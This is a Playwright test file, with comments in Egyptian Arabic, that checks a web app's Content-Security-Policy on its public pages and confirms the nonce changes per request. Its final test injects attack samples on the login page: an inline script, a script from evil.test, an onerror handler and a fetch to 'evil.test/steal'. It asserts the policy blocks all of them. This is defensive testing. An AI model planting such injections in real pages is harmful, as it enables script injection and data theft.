import { test as plain } from "@playwright/test";
import { test, expect } from "./world.mjs";

// كل رحلة تانية بتفشل لوحدها لو CSP منع حاجة (world.mjs). هنا الصفحات العامة، وإن السياسة بتمنع فعلاً
for (const path of ["/", "/terms", "/privacy", "/login", "/signup", "/offline.html", "/مش-موجودة"]) {
  test(`سياسة المتصفح على ${path}: موجودة، والصفحة شغالة من غير مخالفة`, async ({ page }) => {
    const res = await page.goto(path);
    const csp = res.headers()["content-security-policy"];
    expect(csp).toMatch(/script-src 'self' 'nonce-[^']+' 'sha256-[^']+';/);
    expect(csp).not.toMatch(/script-src[^;]*unsafe/);
    await page.waitForLoadState("networkidle");
    if (path !== "/offline.html") expect(await page.evaluate(() => Object.keys(document.body).some((k) => k.startsWith("__react")) || !!Object.keys(document).find((k) => k.startsWith("__react")))).toBe(true); // React اشتغل
  });
}

test("الـ nonce بيتغير مع كل فتحة", async ({ request }) => {
  const nonce = async () => (await request.get("/")).headers()["content-security-policy"].match(/nonce-([^']+)/)[1];
  expect(await nonce()).not.toBe(await nonce());
});

plain("سكربت مزروع في الصفحة، أو جاي من بره، أو بيبعت بيانات لبره: كله ممنوع", async ({ page }) => {
  await page.goto("/login");
  const blocked = await page.evaluate(async () => {
    const seen = [];
    document.addEventListener("securitypolicyviolation", (e) => seen.push(e.effectiveDirective));
    const add = (f) => { const s = document.createElement("script"); f(s); document.body.append(s); };
    add((s) => { s.textContent = "window.hacked = 1"; });
    add((s) => { s.src = "https://evil.test/x.js"; });
    const img = document.createElement("div"); img.innerHTML = '<img src="data:," onerror="window.hacked = 1">'; document.body.append(img);
    await fetch("https://evil.test/steal").catch(() => {});
    await new Promise((r) => setTimeout(r, 500));
    return { seen: [...new Set(seen)].sort(), hacked: window.hacked ?? null };
  });
  expect(blocked).toEqual({ seen: ["connect-src", "script-src-attr", "script-src-elem"], hacked: null });
});
